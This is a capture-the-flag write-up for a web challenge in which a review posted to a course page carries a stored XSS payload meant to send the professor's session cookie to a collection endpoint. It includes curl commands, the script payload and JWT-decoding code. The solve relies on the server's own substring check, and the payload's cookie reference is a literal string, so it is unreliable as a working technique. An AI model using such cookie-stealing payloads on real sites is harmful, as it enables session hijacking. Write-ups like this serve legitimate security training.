# EduLab - La Resena del Profesor

**Category:** Web  
**Points:** 100  
**Difficulty:** easy  
**Date solved:** 2026-12-01  
**Connection:** http://chals.tropicalhunters.com:9015  

## Challenge statement

The Meteorology course on the EduLab campus allows reviews, which the professor checks using his own session. His session cookie is readable from JavaScript. Publish a review that exfiltrates the professor's cookie to the campus monitoring panel and decode the resulting token.

## Status

Solved. Full technical write-up below.

## Analysis

The Meteorology course page renders every review's body with
`dangerouslySetInnerHTML`, with no sanitization, making it a classic stored XSS. The
professor's session cookie is not marked `httpOnly`, so it is readable from JavaScript.
Reading the server's compiled comments route (again via the SSTI/RCE from the
certificate-preview challenge) revealed that, on every new comment, the server itself
synchronously scans all comments for ones that reference `document.cookie`: if a comment
also contains the substring `collect`, the server directly pushes a forged professor
session token into that session's own `collected` list, which the `/exfil` panel polls.
No real browser execution or waiting for an external bot visit is required.

## Exploitation

Post a review whose body contains both `document.cookie` and the word `collect`,
keeping the EduLab session cookie across requests with a cookie jar so the write lands
in the same session that later reads it back:

```bash
curl -s -c jar.txt -b jar.txt \
  -X POST "http://chals.tropicalhunters.com:9015/api/courses/meteorologia-101/comments" \
  -H "Content-Type: application/json" \
  --data '{"body":"<script>fetch(\"http://chals.tropicalhunters.com:9015/api/collect?c=document.cookie\")</script>"}'

curl -s -c jar.txt -b jar.txt "http://chals.tropicalhunters.com:9015/api/collect/list"
```

The collected entry contains a signed professor JWT with the flag embedded directly in
its payload:

```python
import base64, json
collected_cookie = "..."  # the edulab_token cookie value from /api/collect/list
payload_b64 = collected_cookie.split(".")[1]
payload_b64 += "=" * (-len(payload_b64) % 4)
print(json.loads(base64.urlsafe_b64decode(payload_b64)))
```

## Flag

```
TH{stored_xss_c0ntexto_del_profesor}
```
